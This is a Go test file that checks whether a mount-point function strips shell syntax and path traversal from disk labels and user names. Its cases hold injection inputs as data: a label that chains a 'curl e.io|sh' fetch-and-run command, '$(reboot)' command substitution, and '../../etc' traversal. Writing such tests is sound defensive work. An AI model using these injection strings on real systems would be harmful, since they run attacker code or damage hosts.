package model

import (
	"path/filepath"
	"strings"
	"testing"
)

func TestGetMountPointSanitisesLabelsAndNames(t *testing.T) {
	tests := []struct {
		name  string
		input string
		disk  LSBLKModel
	}{
		{"shell syntax in volume label", "", LSBLKModel{Name: "sdb1", Label: "a;curl e.io|sh;#"}},
		{"command substitution in model", "", LSBLKModel{Name: "sdb1", Model: "$(reboot)"}},
		{"path traversal in user name", "../../etc", LSBLKModel{Name: "sdb1"}},
		{"dot-dot user name", "..", LSBLKModel{Name: "sdb1"}},
		{"newline in label", "", LSBLKModel{Name: "sdb1", Label: "x\nroot"}},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			mp := tt.disk.GetMountPoint(tt.input)
			if filepath.Dir(mp) != defaultMountPath {
				t.Fatalf("mount point %q escapes %s", mp, defaultMountPath)
			}
			if strings.ContainsAny(filepath.Base(mp), ";|$()`#\n &<>'\"\\") {
				t.Fatalf("unsafe characters survived in %q", mp)
			}
			if strings.HasPrefix(filepath.Base(mp), ".") {
				t.Fatalf("mount point %q is hidden or relative", mp)
			}
		})
	}
}

func TestGetMountPointKeepsReadableNames(t *testing.T) {
	disk := LSBLKModel{Name: "sdb1", Label: "Backup", Model: "WD-Elements"}
	got := disk.GetMountPoint("Photos")
	if got != "/media/Photos_Backup_WD-Elements" && got != "/media/Photos_Backup_WD-Elements_sdb1" {
		t.Fatalf("unexpected mount point %q", got)
	}
	if SafeName("Fotos_für_Oma") != "Fotos_für_Oma" {
		t.Fatal("non-ASCII letters should be kept")
	}
}
